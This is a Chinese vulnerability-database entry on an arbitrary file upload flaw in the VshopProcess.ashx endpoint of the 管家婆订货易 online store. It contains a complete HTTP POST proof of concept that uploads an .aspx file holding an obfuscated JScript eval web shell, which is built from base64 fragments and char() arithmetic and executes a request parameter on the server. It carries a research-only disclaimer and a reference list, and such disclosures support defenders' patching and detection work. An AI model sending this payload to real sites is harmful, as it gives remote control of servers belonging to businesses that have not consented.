---
title: 管家婆订货易在线商城 VshopProcess.ashx 任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: 管家婆订货易
published: '2024-03-07'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/abb4fb52-763c-48e1-a7b2-4959c74ec872
biupoc_url: https://poc.biu.life/ti/VpcqFI075lC1BTUPWFLBbKkda3owVuwOXExLglqPhFGLxsM-wBrVvwAIFuDJYF9936C8dUD069qOgnKQRKg5sVhk4dsaOV5AXsFaWCRooRru71cEIDRmCwuZGmX9cvmgk0jy4Q
references:
- https://cn-sec.com/archives/2638447.html
- https://www.ddpoc.com/DVB-2024-6236.html
- https://cn-sec.com/archives/2554363.html
- https://cn-sec.com/archives/2548092.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E4%BB%BB%E6%88%91%E8%A1%8C-%E7%AE%A1%E5%AE%B6%E5%A9%86-%E8%AE%A2%E8%B4%A7%E6%98%93%E5%9C%A8%E7%BA%BF%E5%95%86%E5%9F%8E-SelectImage.aspx-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2289946.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%AE%A1%E5%AE%B6%E5%A9%86/%E7%AE%A1%E5%AE%B6%E5%A9%86%E8%AE%A2%E8%B4%A7%E6%98%93%E5%9C%A8%E7%BA%BF%E5%95%86%E5%9F%8EUploadImgNoCheck%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-5353.html
---

# 管家婆订货易在线商城 VshopProcess.ashx 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VpcqFI075lC1BTUPWFLBbKkda3owVuwOXExLglqPhFGLxsM-wBrVvwAIFuDJYF9936C8dUD069qOgnKQRKg5sVhk4dsaOV5AXsFaWCRooRru71cEIDRmCwuZGmX9cvmgk0jy4Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：管家婆订货易
- **收录日期**：2024-03-07
- **PoC 状态**：Public

## 描述

管家婆订货易在线商城 VshopProcess.ashx 存在任意文件上传漏洞，攻击者可利用此漏洞获取服务器权限

## PoC

```http
POST /API/VshopProcess.ashx?action=PostFileImg HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 992
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryirk5kyptosrklo8s
User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, likeGecko) Chrome/57.0.578.100 Safari/537.36

------WebKitFormBoundaryirk5kyptosrklo8s
Content-Disposition: form-data; name="fileup1i"; filename="pol0qqmknz.aspx"
Content-Type: image/jpeg

<%@Page Language="Jscript"%>
<%eval(System.Text.Encoding.GetEncoding(936).GetString(System.Convert.FromBase64String('MzYwN'+'jA7dm'+'FyIHN'+'hZmU9'+''+System.Text.Encoding.GetEncoding(936).GetString(System.Convert.FromBase64String('SQ=='))+System.Text.Encoding.GetEncoding(936).GetString(System.Convert.FromBase64String('bg=='))+char(0x271-0x21b)+System.Text.Encoding.GetEncoding(936).GetString(System.Convert.FromBase64String('dQ=='))+char(0x250-0x1ed)+''+''+System.Text.Encoding.GetEncoding(936).GetString(System.Convert.FromBase64String('Mg=='))+char(267-197)+char(0x1874b/0x397)+System.Text.Encoding.GetEncoding(936).GetString(System.Convert.FromBase64String('Wg=='))+char(0xde17/0x2ad)+''+'I7ZXZ'+'hbChS'+'ZXF1Z'+'XN0Lk'+'l0ZW1'+'bJ2Rh'+'eWluZ'+'yddLC'+'BzYWZ'+'lKTsx'+'MDgxO'+'DA7'+'')));%>

------WebKitFormBoundaryirk5kyptosrklo8s--
```

独立文件：[`pocs/2024/2024_管家婆订货易在线商城-vshopprocess-ashx-任意文件上传漏洞.http`](../../pocs/2024/2024_管家婆订货易在线商城-vshopprocess-ashx-任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/abb4fb52-763c-48e1-a7b2-4959c74ec872
- https://cn-sec.com/archives/2638447.html
- https://www.ddpoc.com/DVB-2024-6236.html
- https://cn-sec.com/archives/2554363.html
- https://cn-sec.com/archives/2548092.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E4%BB%BB%E6%88%91%E8%A1%8C-%E7%AE%A1%E5%AE%B6%E5%A9%86-%E8%AE%A2%E8%B4%A7%E6%98%93%E5%9C%A8%E7%BA%BF%E5%95%86%E5%9F%8E-SelectImage.aspx-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2289946.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%AE%A1%E5%AE%B6%E5%A9%86/%E7%AE%A1%E5%AE%B6%E5%A9%86%E8%AE%A2%E8%B4%A7%E6%98%93%E5%9C%A8%E7%BA%BF%E5%95%86%E5%9F%8EUploadImgNoCheck%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-5353.html
